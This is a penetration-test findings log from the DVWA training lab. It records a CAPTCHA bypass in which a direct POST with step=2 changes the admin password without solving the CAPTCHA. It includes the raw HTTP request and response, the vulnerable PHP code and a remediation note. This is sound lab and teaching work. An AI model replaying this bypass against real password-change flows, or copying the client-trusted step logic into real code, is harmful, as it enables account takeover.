# Findings Log — DVWA Insecure CAPTCHA, Security: Low

## F-001 — Password change is reachable by skipping straight to step 2
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL]vulnerabilities/captcha/
- Timestamp: 2026-08-18T13:41:07Z
- Description: LOW assumes users must complete the CAPTCHA on step 1 before reaching step 2. Posting directly to `step=2` bypassed CAPTCHA entirely and changed the password.
- Evidence:
  - Password set to: `CaptchaLow20260818!`
  - Verification: fresh login with `admin / CaptchaLow20260818!` succeeded
  - Screenshot: ![CAPTCHA low result](evidence/captcha-low-result.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/captcha/ HTTP/1.1
Host: [REDACTED_LOCAL_HOST]
Cookie: PHPSESSID=le1c35o6k89o1lcs92pdlh3l91; security=low
Content-Type: application/x-www-form-urlencoded

step=2&password_new=CaptchaLow20260818!&password_conf=CaptchaLow20260818!&Change=Change&proof=captcha-low-20260818
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```
- Impact: Automated password changes can bypass the CAPTCHA gate entirely.
- Remediation: Enforce CAPTCHA validation server-side in the same transaction as the password change.
- Vulnerable code:
```php
if( isset( $_POST[ 'Change' ] ) && ( $_POST[ 'step' ] == '2' ) ) {
    ...
    $insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . dvwaCurrentUser() . "';";
```
- Why it is vulnerable: the state transition to step 2 is trusted from client input without re-checking CAPTCHA.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\captcha\source\low.php`
